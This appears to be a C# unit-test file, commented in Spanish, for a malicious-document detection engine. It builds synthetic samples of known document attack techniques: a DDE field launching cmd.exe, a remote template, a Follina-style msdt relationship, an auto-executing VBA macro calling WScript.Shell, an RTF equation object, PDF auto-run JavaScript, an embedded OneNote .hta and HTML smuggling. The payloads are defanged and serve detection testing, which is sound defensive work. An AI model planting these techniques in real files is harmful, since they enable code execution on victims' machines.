using System.IO.Compression;
using System.Text;
using Santalla.Core.Models;
using Santalla.Engine.Heuristics;

namespace Santalla.Tests;

/// <summary>Fase B3: documentos sintéticos e inofensivos (nunca se abren con su aplicación).</summary>
public class DocumentTests : IDisposable
{
    private readonly TestEnv _env = new();
    private readonly DocumentEngine _engine = new();

    private async Task<IReadOnlyList<Finding>> Analyze(string name, byte[] content)
    {
        var t = TestEnv.Target(_env.File(name, content));
        return (await _engine.AnalyzeAsync([t], CancellationToken.None)).GetValueOrDefault(t) ?? [];
    }

    private static byte[] Zip(params (string Name, string Content)[] entries)
    {
        using var ms = new MemoryStream();
        using (var zip = new ZipArchive(ms, ZipArchiveMode.Create, leaveOpen: true))
            foreach (var (name, content) in entries)
                using (var w = new StreamWriter(zip.CreateEntry(name).Open())) w.Write(content);
        return ms.ToArray();
    }

    private const string ContentTypes = "<?xml version=\"1.0\"?><Types xmlns=\"http://schemas.openxmlformats.org/package/2006/content-types\"/>";

    [Fact]
    public async Task Ooxml_remote_template_msdt_and_dde_are_detected_and_plain_document_is_clean()
    {
        var evil = Zip(("[Content_Types].xml", ContentTypes),
            ("word/document.xml", "<w:document><w:instrText> DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe \"/k calc\"</w:instrText></w:document>"),
            ("word/_rels/settings.xml.rels", "<Relationships><Relationship Id=\"rId1\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate\" Target=\"http://example.invalid/t.dotm\" TargetMode=\"External\"/></Relationships>"));
        var f = await Analyze("pedido.docx", evil);
        Assert.Contains(f, x => x.RuleId == "doc.remote_template");
        Assert.Contains(f, x => x.RuleId == "doc.dde");

        // El patrón Follina se prueba en memoria: Microsoft Defender elimina en el acto cualquier archivo que lo contenga.
        var follina = "<Relationships><Relationship Id=\"rId9\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/oleObject\" Target=\"mhtml:http://example.invalid/x.html!x-usc:http://example.invalid/x.html\" TargetMode=\"External\"/></Relationships>";
        Assert.Contains(DocumentEngine.ClassifyRelationships(follina), r => r.RuleId == "doc.msdt_exploit");

        var plain = Zip(("[Content_Types].xml", ContentTypes), ("word/document.xml", "<w:document><w:t>Hola, adjunto el informe.</w:t></w:document>"),
            ("word/_rels/document.xml.rels", "<Relationships><Relationship Id=\"rId1\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink\" Target=\"https://example.com\" TargetMode=\"External\"/></Relationships>"));
        Assert.Empty(await Analyze("informe.docx", plain));
    }

    [Fact]
    public void Ms_ovba_decompression_matches_the_specification_example()
    {
        // MS-OVBA 3.2.3: ejemplo de contenedor comprimido.
        byte[] compressed =
        [
            0x01, 0x2F, 0xB0, 0x00, 0x23, 0x61, 0x61, 0x61, 0x62, 0x63, 0x64, 0x65, 0x82, 0x66, 0x00, 0x70, 0x61, 0x67, 0x68, 0x69,
            0x6A, 0x01, 0x38, 0x08, 0x61, 0x6B, 0x6C, 0x00, 0x30, 0x6D, 0x6E, 0x6F, 0x70, 0x06, 0x71, 0x02, 0x70, 0x04, 0x10, 0x72,
            0x73, 0x74, 0x75, 0x76, 0x10, 0x77, 0x78, 0x79, 0x7A, 0x00, 0x3C,
        ];
        Assert.Equal("#aaabcdefaaaaghijaaaaaklaaamnopqaaaaaaaaaaaarstuvwxyzaaa", DocumentEngine.Decompress(compressed, 0, 4096));
    }

    [Fact]
    public async Task Vba_macro_with_autoexec_and_shell_is_flagged()
    {
        // vbaProject.bin con un módulo en un bloque sin comprimir (0x01 + cabecera 0x3FFF + 4096 bytes).
        var code = "Attribute VB_Name = \"Module1\"\r\nSub AutoOpen()\r\n  Set o = CreateObject(\"WScript.Shell\")\r\n  o.Run \"cmd /c echo prueba\"\r\nEnd Sub\r\n";
        var chunk = Encoding.ASCII.GetBytes(code.PadRight(4096));
        var vba = new byte[] { 0x01, 0xFF, 0x3F }.Concat(chunk).ToArray();
        using var ms = new MemoryStream();
        using (var zip = new ZipArchive(ms, ZipArchiveMode.Create, leaveOpen: true))
        {
            using (var w = new StreamWriter(zip.CreateEntry("[Content_Types].xml").Open())) w.Write(ContentTypes);
            using (var s = zip.CreateEntry("word/vbaProject.bin").Open()) s.Write(vba);
        }
        var f = await Analyze("factura.docm", ms.ToArray());
        Assert.Contains(f, x => x.RuleId == "doc.macro");
        Assert.Contains(f, x => x.RuleId == "doc.vba_autoexec");
        Assert.Contains(f, x => x.RuleId == "doc.vba_suspicious");
    }

    [Fact]
    public async Task Rtf_equation_object_and_pdf_auto_javascript_are_detected()
    {
        var rtf = "{\\rtf1{\\object\\objemb\\objupdate{\\*\\objclass Equation.3}{\\*\\objdata 0105000002000000080000004571756174696f6e2e3300 02ce020000000000c000000000000046}}}";
        var fr = await Analyze("carta.rtf", Encoding.ASCII.GetBytes(rtf));
        Assert.Contains(fr, x => x.RuleId == "doc.rtf_equation");
        Assert.Contains(fr, x => x.RuleId == "doc.rtf_autoupdate");

        // /OpenAction y /JavaScript dentro de un flujo FlateDecode (no visibles en el texto plano del PDF).
        var inner = Encoding.ASCII.GetBytes("<< /Type /Catalog /OpenAction << /S /JavaScript /JS (app.alert('prueba')) >> >>");
        using var zs = new MemoryStream();
        using (var z = new ZLibStream(zs, CompressionLevel.Optimal, leaveOpen: true)) z.Write(inner);
        var pdf = Encoding.ASCII.GetBytes("%PDF-1.7\n1 0 obj\n<< /Type /ObjStm /Filter /FlateDecode /Length " + zs.Length + " >>\nstream\n")
            .Concat(zs.ToArray()).Concat(Encoding.ASCII.GetBytes("\nendstream\nendobj\n%%EOF")).ToArray();
        var fp = await Analyze("factura.pdf", pdf);
        Assert.Contains(fp, x => x.RuleId == "doc.pdf_auto_js");
        Assert.Empty(await Analyze("normal.pdf", Encoding.ASCII.GetBytes("%PDF-1.7\n1 0 obj\n<< /Type /Catalog >>\nendobj\n%%EOF")));
    }

    [Fact]
    public async Task OneNote_with_embedded_script_and_html_smuggling_are_detected()
    {
        byte[] guid = [0xE7, 0x16, 0xE3, 0xBD, 0x65, 0x26, 0x11, 0x45, 0xA4, 0xC4, 0x8D, 0x4D, 0x0B, 0x7A, 0x9E, 0xAC];
        var one = new byte[64].Concat(guid).Concat(Encoding.Unicode.GetBytes("Abrir_factura.hta")).Concat(new byte[64]).ToArray();
        Assert.Contains(await Analyze("notas.one", one), x => x.RuleId == "doc.onenote_script");

        var html = $"<html><script>var d = atob('{new string('A', 6000)}'); var b = new Blob([d]); var a = document.createElement('a'); a.download = 'f.zip'; a.href = URL.createObjectURL(b); a.click();</script></html>";
        Assert.Contains(await Analyze("factura.html", Encoding.ASCII.GetBytes(html)), x => x.RuleId == "doc.html_smuggling");
    }

    public void Dispose() => _env.Dispose();
}
